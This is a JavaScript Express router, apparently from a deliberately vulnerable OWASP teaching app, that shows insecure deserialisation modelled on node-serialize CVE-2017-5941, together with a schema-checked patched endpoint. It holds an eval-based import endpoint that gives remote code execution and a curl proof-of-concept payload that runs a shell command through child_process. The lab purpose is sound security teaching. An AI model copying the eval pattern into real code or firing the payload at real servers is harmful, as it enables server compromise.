// A08 — Software & Data Integrity Failures (stub-with-payload).
// Demonstrates: insecure deserialisation via untrusted JSON-with-functions
// pattern (similar to node-serialize CVE-2017-5941). Reaches RCE.
const express = require('express');
const router = express.Router();

router.get('/', (req, res) => {
  res.send(`
    <h1>A08 — Software & Data Integrity Failures</h1>
    <p>POST a "config" to <code>/a08/import-config</code>. The server parses it and
       — for "convenience" — evaluates any string starting with <code>_$$ND_FUNC$$_</code>
       as a function (the same anti-pattern that broke node-serialize).</p>
    <pre>curl -X POST -H 'Content-Type: application/json' \\
  -d '{"hook":"_$$ND_FUNC$$_function(){require(\\\"child_process\\\").exec(\\\"id\\\",function(e,o){console.log(o)})}()"}' \\
  http://localhost:3000/a08/import-config</pre>
    <p>Watch the server console.</p>
    <p>Patched: <code>/a08/patched/import-config</code> accepts JSON only, with a strict schema.</p>
    <p><a href="/">← back</a></p>
  `);
});

router.post('/import-config', express.json(), (req, res) => {
  const body = req.body || {};
  const out = {};
  for (const [k, v] of Object.entries(body)) {
    if (typeof v === 'string' && v.startsWith('_$$ND_FUNC$$_')) {
      const code = v.slice('_$$ND_FUNC$$_'.length);
      // VULNERABLE: eval() runs inside this module's scope, so the gadget
      // has access to require(...) just like the original node-serialize
      // CVE-2017-5941. An IIFE payload (`...}()`) self-executes on "deserialise".
      // eslint-disable-next-line no-eval
      const fn = eval('(' + code + ')');
      if (typeof fn === 'function') fn();
      out[k] = String(fn);
    } else {
      out[k] = v;
    }
  }
  res.json({ imported: out });
});

router.post('/patched/import-config', express.json(), (req, res) => {
  const body = req.body || {};
  const ALLOWED = { hook: 'string', timeoutMs: 'number', enabled: 'boolean' };
  const cleaned = {};
  for (const [k, v] of Object.entries(body)) {
    if (!(k in ALLOWED)) continue;
    if (typeof v !== ALLOWED[k]) return res.status(400).json({ error: `bad type for ${k}` });
    cleaned[k] = v;
  }
  res.json({ imported: cleaned });
});

module.exports = router;
